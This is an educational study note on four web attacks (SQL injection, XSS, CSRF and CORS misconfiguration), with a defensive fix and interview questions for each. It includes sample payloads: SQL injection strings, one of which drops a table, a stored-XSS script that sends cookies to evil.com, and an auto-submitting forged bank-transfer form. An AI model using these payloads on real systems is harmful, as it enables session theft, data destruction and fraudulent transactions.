---
title: Web Attacks — CSRF, XSS, CORS & SQL Injection
group: Security
tone: hld
level: Intermediate
tagline: The four classics every backend must defend against, with how each attack works and the fix.
source: Shrayansh · Understand Attacks: CSRF, XSS, CORS, SQL Injection
---
## SQL Injection
**Attack:** user input is concatenated into SQL.
```text
 query = "SELECT * FROM users WHERE name = '" + input + "'"
 input = ' OR '1'='1' --        → returns every user
 input = '; DROP TABLE users; --
```
**Fix:** **parameterised queries / prepared statements** (`WHERE name = ?`) — input is always treated as data. Plus ORMs, least-privilege DB users, input validation.

## XSS — Cross-Site Scripting
**Attack:** attacker gets their JavaScript to run in *your* site in a victim's browser.
- **Stored** — a comment `<script>fetch('evil.com?c='+document.cookie)</script>` saved in the DB and shown to everyone.
- **Reflected** — script in a URL parameter echoed back in the page.
- **DOM-based** — client JS writes untrusted data into the DOM (`innerHTML`).

Impact: steal session tokens, act as the user, deface pages.
**Fix:** **escape/encode output** by context (frameworks like React do this by default — avoid `dangerouslySetInnerHTML`), sanitise rich HTML (DOMPurify), **Content-Security-Policy** header, `HttpOnly` cookies so JS can't read them.

## CSRF — Cross-Site Request Forgery
**Attack:** you're logged into `bank.com` (cookie stored). You visit `evil.com`, which contains:
```html
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="50000">
</form><script>document.forms[0].submit()</script>
```
The browser **automatically attaches your bank cookie** → transfer succeeds.
**Fix:** `SameSite=Lax/Strict` cookies (blocks cross-site cookie sending), **anti-CSRF tokens** (random token in the form that evil.com can't read), check `Origin`/`Referer`, never change state with GET. Token-in-header auth (Bearer JWT) isn't vulnerable because browsers don't attach headers automatically.

## CORS — Cross-Origin Resource Sharing
Not an attack — a **browser security relaxation**. By default the **Same-Origin Policy** stops JS on `app.com` from reading responses from `api.other.com`. CORS lets a server opt in:
```text
 Browser → OPTIONS /data  (preflight)  Origin: https://app.com
 Server  → Access-Control-Allow-Origin: https://app.com
           Access-Control-Allow-Methods: GET, POST
           Access-Control-Allow-Credentials: true
```
**Misconfiguration is the risk:** `Access-Control-Allow-Origin: *` with credentials, or reflecting any `Origin` back, lets any site read your users' data. **Fix:** an explicit allow-list of origins. Remember CORS is enforced by browsers only — it is not server-side access control.

## Quick reference
| Attack | Root cause | Primary fix |
|---|---|---|
| SQLi | input treated as code in SQL | prepared statements |
| XSS | input treated as code in HTML/JS | output encoding + CSP |
| CSRF | browser auto-sends cookies | SameSite + CSRF tokens |
| CORS misconfig | over-permissive allowed origins | strict origin allow-list |

## Interview questions
<details><summary>How do you prevent SQL injection?</summary>

Parameterised queries / prepared statements so input is always data, never code.

</details>
<details><summary>How does SameSite help against CSRF?</summary>

Browsers don't send the cookie on cross-site requests, so a forged form on another site isn't authenticated.

</details>
<details><summary>Is CORS a server-side security control?</summary>

No. Browsers enforce it; it relaxes the same-origin policy. Servers still need real authentication and authorization.

</details>

## Takeaway
Never let user input become code (SQLi, XSS); never let the browser's automatic cookies act alone (CSRF); open cross-origin access deliberately, not broadly (CORS).
